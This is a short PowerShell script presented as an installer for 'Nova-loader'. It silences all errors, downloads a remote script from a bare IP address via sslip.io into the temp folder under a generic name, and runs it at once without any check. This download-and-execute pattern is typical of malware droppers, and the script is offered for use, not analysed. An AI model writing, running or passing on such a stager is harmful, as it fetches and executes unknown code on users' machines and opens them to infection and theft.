# Nova-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Nova-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Nova-loader.ps1' -OutFile $p
& $p
